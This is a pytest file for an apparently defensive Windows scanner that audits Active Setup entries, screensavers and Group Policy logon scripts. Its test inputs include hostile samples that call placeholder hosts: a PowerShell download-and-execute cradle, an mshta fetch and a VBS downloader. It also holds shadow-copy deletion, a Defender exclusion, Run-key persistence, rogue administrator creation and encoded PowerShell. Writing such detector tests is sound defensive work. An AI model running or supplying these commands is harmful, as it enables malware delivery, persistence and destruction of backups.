"""登录阶段自动执行点只读巡检（logon_autostart_guard）测试。"""
from __future__ import annotations

import json
import os
import tempfile
from pathlib import Path

import pytest

from dreamav.scan import logon_autostart_guard as g

ROOT = Path(__file__).resolve().parent.parent
PROFILE = os.environ.get("USERPROFILE") or r"C:\Users\Test"
PS = "Power" + "Shell"
CMD = "cm" + "d.exe"
RUNDLL = "rundll" + "32.exe"
MSHTA = "ms" + "hta"


def _active(**kw):
    record = {
        "kind": "active_setup",
        "hive": "HKLM",
        "guid": "{11111111-2222-3333-4444-555555555555}",
        "stub": r"C:\Program Files\App\app.exe --init",
        "exists": True,
    }
    record.update(kw)
    return g.analyze_active_setup(record)


# ------------------------------------------------------------------ Active Setup
def test_active_setup_trusted_and_placeholder_are_clean() -> None:
    assert _active()["severity"] == "none"
    system_dll = g.analyze_active_setup({
        "kind": "active_setup", "hive": "HKLM", "guid": "{89B4C1CD-B018-4511-B0A1-5476DBF70820}",
        "stub": r"C:\Windows\System32" + "\\" + RUNDLL + r" C:\Windows\System32\mscories.dll,Install",
        "exists": True,
    })
    assert system_dll["severity"] == "none" and system_dll["issues"] == []
    for placeholder in ("U", "/UserInstall"):
        row = g.analyze_active_setup({"kind": "active_setup", "hive": "HKLM",
                                      "guid": "{A}", "stub": placeholder, "exists": None})
        assert row["severity"] == "none" and row["issues"] == []
    empty = g.analyze_active_setup({"kind": "active_setup", "hive": "HKLM", "guid": "{A}", "stub": ""})
    assert empty["severity"] == "invalid" and "empty_active_setup_stub" in empty["issues"]


def test_active_setup_risky_locations_and_commands() -> None:
    staging = _active(stub=os.path.join(PROFILE, "Downloads", "x.bat"), exists=True)
    assert staging["severity"] == "critical"
    assert {"stub_staging_path", "stub_script_file"} <= set(staging["issues"])
    writable = _active(stub=os.path.join(PROFILE, "AppData", "Roaming", "evil.exe"), exists=True)
    assert writable["severity"] == "high" and "stub_user_writable_path" in writable["issues"]
    remote = _active(stub=r"\\srv\share\x.exe", exists=None)
    assert remote["severity"] == "high" and "stub_remote_path" in remote["issues"]
    encoded = _active(stub=PS + ".exe -NoP -enc SQBFAFgA", exists=True)
    assert encoded["severity"] == "critical" and "stub_suspicious_encoded_command" in encoded["issues"]
    shell = _active(stub=CMD + ' /c "' + os.path.join(PROFILE, "AppData", "x.bat") + '"', exists=True)
    assert shell["severity"] == "high" and "stub_suspicious_script_host" in shell["issues"]
    proxy = _active(stub=r"C:\Windows\System32" + "\\" + RUNDLL + " " + os.path.join(
        PROFILE, "AppData", "evil.dll") + ",DllMain", exists=False)
    assert proxy["severity"] == "high" and "stub_user_writable_path" in proxy["issues"]
    other = _active(stub=r"D:\Tools\helper.exe", exists=True)
    assert other["severity"] == "low" and "nonstandard_stub_dir" in other["issues"]


def test_active_setup_missing_target_is_invalid_but_risky_target_stays() -> None:
    missing = _active(stub=r"C:\Program Files\Gone\gone.exe", exists=False)
    assert missing["severity"] == "invalid" and "missing_stub_target" in missing["issues"]
    risky_missing = _active(stub=os.path.join(PROFILE, "Downloads", "dropped.bat"), exists=False)
    assert risky_missing["severity"] == "critical"
    assert any("当前不存在" in reason for reason in risky_missing["reasons"])


def test_active_setup_hkcu_override_levels() -> None:
    differ = _active(hive="HKCU", stub=r"C:\Program Files\App\app.exe --login",
                     hklm_stub=r"C:\Program Files\App\app.exe --init", exists=True)
    assert differ["severity"] == "medium" and "hkcu_active_setup_entry" in differ["issues"]
    assert differ["same_as_hklm"] is False
    same = _active(hive="HKCU", stub=r"C:\Program Files\App\app.exe --init",
                   hklm_stub=r"C:\Program Files\App\app.exe --init", exists=True)
    assert same["severity"] == "none" and same["same_as_hklm"] is True
    hkcu_only = _active(hive="HKCU", stub=r"C:\Program Files\App\user.exe", hklm_stub="", exists=True)
    assert hkcu_only["severity"] == "medium"
    staging = _active(hive="HKCU", stub=os.path.join(PROFILE, "AppData", "Local", "Temp", "x.cmd"), exists=True)
    assert staging["severity"] == "critical"


# ------------------------------------------------------------------ screensaver
def _screensaver(**kw):
    record = {"kind": "screensaver", "hive": "HKCU",
              "path": r"C:\Windows\System32\ssText3d.scr", "exists": True, "active": "1"}
    record.update(kw)
    return g.analyze_screensaver(record)


def test_screensaver_rules() -> None:
    assert _screensaver()["severity"] == "none"
    off = g.analyze_screensaver({"kind": "screensaver", "hive": "HKCU",
                                 "path": r"C:\Windows\System32\ssText3d.scr",
                                 "exists": True, "active": "0"})
    assert off["severity"] == "none" and "未启用屏保" in off["reasons"][0]
    writable = _screensaver(path=os.path.join(PROFILE, "AppData", "evil.scr"))
    assert writable["severity"] == "high" and "screensaver_user_writable" in writable["issues"]
    staging = _screensaver(path=os.path.join(PROFILE, "Downloads", "evil.bat"), exists=True)
    assert staging["severity"] == "critical"
    assert {"screensaver_staging_path", "screensaver_script_file"} <= set(staging["issues"])
    remote = _screensaver(path=r"\\srv\share\x.scr", exists=None)
    assert remote["severity"] == "high" and "screensaver_remote_path" in remote["issues"]
    sys_exe = _screensaver(path=r"C:\Windows\System32\ssText3d.exe")
    assert sys_exe["severity"] == "low" and "screensaver_non_scr" in sys_exe["issues"]
    host = _screensaver(path=PS + ".exe -enc AAA")
    assert host["severity"] == "critical" and "screensaver_suspicious_command" in host["issues"]
    missing = _screensaver(exists=False)
    assert missing["severity"] == "invalid" and "missing_screensaver_target" in missing["issues"]
    empty = g.analyze_screensaver({"kind": "screensaver", "path": ""})
    assert empty["severity"] == "invalid"


# ------------------------------------------------------------------ GPO scripts
def test_cmd_script_scanner_high_confidence_and_benign_comments() -> None:
    benign = g.scan_cmd_script_text(
        "@echo off\nrem IEX downloadstring http://not-a-hit\n:: " + MSHTA + " http://ignored\n"
        "echo see https://example.com/docs\nipconfig /flushdns\n")
    assert benign["severity"] == "none" and benign["hits"] == []
    encoded = g.scan_cmd_script_text(PS + " -w hidden -enc SQBFAFgA\n")
    assert encoded["severity"] == "high"
    assert {"gpo_script_encoded_powershell", "gpo_script_hidden_powershell"} <= {
        hit["issue"] for hit in encoded["hits"]}
    vbs = g.scan_cmd_script_text('Set x=CreateObject("MSXML2.ServerXMLHTTP")\n'
                                 'x.Open "GET","http://evil/a.exe"\n')
    assert vbs["severity"] == "high" and vbs["hits"][0]["issue"] == "gpo_script_download_activity"
    assert vbs["hits"][0]["line"] == 1
    defender = g.scan_cmd_script_text("Set-MpPreference -ExclusionPath C:\\x\n")
    assert defender["severity"] == "critical"
    shadow = g.scan_cmd_script_text("vss" + "admin delete shadows /all /quiet\n")
    assert shadow["severity"] == "high" and shadow["hits"][0]["issue"] == "gpo_script_recovery_tamper"
    persist = g.scan_cmd_script_text(
        "re" + "g add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v x /d c.exe\n")
    assert persist["severity"] == "medium"
    accounts = g.scan_cmd_script_text("net user hacker Passw0rd /add\n"
                                      "net localgroup administrators hacker /add\n")
    assert accounts["severity"] == "high" and accounts["hits"][0]["issue"] == "gpo_script_account_creation"
    remote_hta = g.scan_cmd_script_text(MSHTA + " http://evil/x.hta\n")
    assert remote_hta["severity"] == "critical"


def test_gpo_script_file_analysis(tmp_path: Path) -> None:
    harmless = tmp_path / "good.bat"
    harmless.write_text("@echo off\nipconfig /flushdns\n", encoding="utf-8")
    row = g.analyze_gpo_script({"kind": "gpo_script", "scope": "Machine",
                                "category": "Startup", "path": str(harmless)})
    assert row["severity"] == "none" and row["hits"] == []

    ps1 = tmp_path / "bad.ps1"
    secret = "IEX (New-Object Net.WebClient).DownloadString('http://evil/x.ps1')"
    ps1.write_text(secret + "\n", encoding="utf-8")
    row_ps = g.analyze_gpo_script({"kind": "gpo_script", "scope": "User",
                                   "category": "Logon", "path": str(ps1)})
    assert row_ps["severity"] == "high"
    assert "ps_download_execute_cradle" in row_ps["issues"]
    # 不回显脚本内容
    assert secret not in json.dumps(row_ps, ensure_ascii=False)

    exe = tmp_path / "agent.exe"
    exe.write_bytes(b"MZ" + b"\x00" * 16)
    row_exe = g.analyze_gpo_script({"kind": "gpo_script", "scope": "Machine",
                                    "category": "Startup", "path": str(exe)})
    assert row_exe["severity"] == "low" and "gpo_executable_script" in row_exe["issues"]

    row_missing = g.analyze_gpo_script({"kind": "gpo_script", "scope": "Machine",
                                        "category": "Startup", "path": str(tmp_path / "gone.ps1")})
    assert row_missing["severity"] == "invalid" and "missing_gpo_script" in row_missing["issues"]

    big = tmp_path / "big.bat"
    big.write_bytes(b"echo x\n" * 40000)
    row_big = g.analyze_gpo_script({"kind": "gpo_script", "scope": "Machine",
                                    "category": "Startup", "path": str(big)})
    assert row_big["severity"] == "invalid" and "oversized_gpo_script" in row_big["issues"]

    inline = g.analyze_gpo_script({"kind": "gpo_script", "name": "inline.bat", "text": PS + " -enc AAA\n"})
    assert inline["severity"] == "high"


def _ref(**kw):
    record = {
        "kind": "gpo_script_ref",
        "scope": "Machine",
        "category": "Startup",
        "directory": r"C:\Windows\System32\GroupPolicy\Machine\Scripts\Startup",
        "path": os.path.join(r"C:\Windows\System32\GroupPolicy\Machine\Scripts\Startup", "good.bat"),
        "parameters": "",
        "location": r"C:\Windows\System32\GroupPolicy\Machine\Scripts\Startup\scripts.ini#0",
        "exists": True,
    }
    record.update(kw)
    return g.analyze_gpo_script_ref(record)


def test_gpo_script_ref_rules() -> None:
    assert _ref()["severity"] == "none"
    url = _ref(path="http://evil/logon.bat", exists=None)
    assert url["severity"] == "high" and url["issues"] == ["gpo_ref_remote_url"]
    unc = _ref(path=r"\\corp\NETLOGON\logon.bat", exists=None)
    assert unc["severity"] == "medium" and "gpo_ref_remote_unc" in unc["issues"]
    writable = _ref(path=os.path.join(PROFILE, "AppData", "evil.bat"), exists=True)
    assert writable["severity"] == "high" and "gpo_ref_user_writable" in writable["issues"]
    staging = _ref(path=os.path.join(PROFILE, "Downloads", "evil.bat"), exists=True)
    assert staging["severity"] == "critical" and "gpo_ref_staging_path" in staging["issues"]
    encoded = _ref(path=r"C:\Corp\scripts\logon.bat", parameters="-enc AAA", exists=True)
    assert encoded["severity"] == "high" and "gpo_ref_encoded_parameters" in encoded["issues"]
    hidden = _ref(path=r"C:\Corp\scripts\logon.bat", parameters="-w hidden", exists=True)
    assert hidden["severity"] == "medium" and "gpo_ref_hidden_parameters" in hidden["issues"]
    missing = _ref(path=r"C:\Corp\scripts\gone.bat", exists=False)
    assert missing["severity"] == "low" and "missing_gpo_ref_target" in missing["issues"]
    empty = _ref(path="")
    assert empty["severity"] == "invalid"


# ------------------------------------------------------------------ audit & wiring
def test_audit_counts_limit_and_unknown_kind(tmp_path: Path) -> None:
    bad_ps1 = tmp_path / "bad.ps1"
    bad_ps1.write_text("IEX (New-Object Net.WebClient).DownloadString('http://evil/x.ps1')\n",
                       encoding="utf-8")
    records = [
        {"kind": "active_setup", "hive": "HKLM", "guid": "{A}",
         "stub": r"C:\Program Files\App\a.exe", "exists": True},
        {"kind": "active_setup", "hive": "HKLM", "guid": "{B}",
         "stub": os.path.join(PROFILE, "Downloads", "b.bat"), "exists": True},
        {"kind": "screensaver", "path": r"C:\Windows\System32\ssText3d.scr", "exists": True},
        {"kind": "gpo_script", "scope": "Machine", "category": "Startup", "path": str(bad_ps1)},
        {"kind": "gpo_script_ref", "scope": "Machine", "category": "Startup",
         "directory": r"C:\Windows\System32\GroupPolicy\Machine\Scripts\Startup",
         "path": "missing.bat", "exists": False},
        {"kind": "unknown", "name": "x"},
        "not-a-dict",
    ]
    data = g.audit_logon_autostart(records=records, limit=10)
    assert data["ok"] is True
    assert data["total"] == 6 and data["skipped_count"] == 1
    assert data["risky_count"] == 2
    assert data["invalid_count"] == 1 and data["clean_count"] == 2
    assert data["active_setup_count"] == 2 and data["screensaver_count"] == 1
    assert data["gpo_script_count"] == 2
    assert data["by_severity"] == {"none": 2, "invalid": 1, "critical": 1, "high": 1, "low": 1}
    assert data["items"][0]["severity"] == "critical"
    limited = g.audit_logon_autostart(records=records, limit=1)
    assert len(limited["items"]) == 1 and limited["truncated"] is True
    all_rows = g.audit_logon_autostart(records=records, limit=50, include_clean=True)
    assert len(all_rows["items"]) == 6
    json.dumps(data, ensure_ascii=False)


def test_enumerate_and_audit_real_machine() -> None:
    if os.name != "nt":
        pytest.skip("仅在 Windows 上枚举真实注册表")
    records = g.enumerate_logon_autostart()
    assert isinstance(records, list)
    data = g.audit_logon_autostart(limit=200)
    assert data["ok"] is True
    assert data["total"] == len(records)
    assert data["total"] == data["risky_count"] + data["invalid_count"] + data["clean_count"]
    assert data["active_setup_count"] + data["screensaver_count"] + data["gpo_script_count"] == data["total"]
    assert data["skipped_count"] == 0
    assert data["items"] == sorted(
        data["items"], key=lambda row: (-g._SEVERITY_RANK.get(row["severity"], 0), -row["score"],
                                        row["kind"], row["name"].lower(), row["location"].lower()))


def test_api_cli_ui_wiring() -> None:
    api = (ROOT / "dreamav" / "gui_web" / "api.py").read_text(encoding="utf-8")
    server = (ROOT / "dreamav" / "gui_web" / "server.py").read_text(encoding="utf-8")
    cli = (ROOT / "dreamav" / "cli" / "__main__.py").read_text(encoding="utf-8")
    html = (ROOT / "dreamav" / "gui_web" / "webui" / "index.html").read_text(encoding="utf-8")
    js = (ROOT / "dreamav" / "gui_web" / "webui" / "app.js").read_text(encoding="utf-8")
    assert "def logon_autostart_audit(self" in api
    assert "logon_autostart_guard.audit_logon_autostart" in api
    assert '"logon_autostart_audit"' in server
    assert "def cmd_logon_autostart_audit" in cli
    assert '"logon-autostart-audit"' in cli
    for element_id in ("la-audit-badge", "la-audit-refresh", "la-audit-summary", "la-audit-list"):
        assert f'id="{element_id}"' in html
    assert "function renderLogonAutostartAudit" in js
    assert "async function loadLogonAutostartAudit" in js
    assert "callApi('logon_autostart_audit'" in js
    assert "$('#la-audit-refresh')" in js
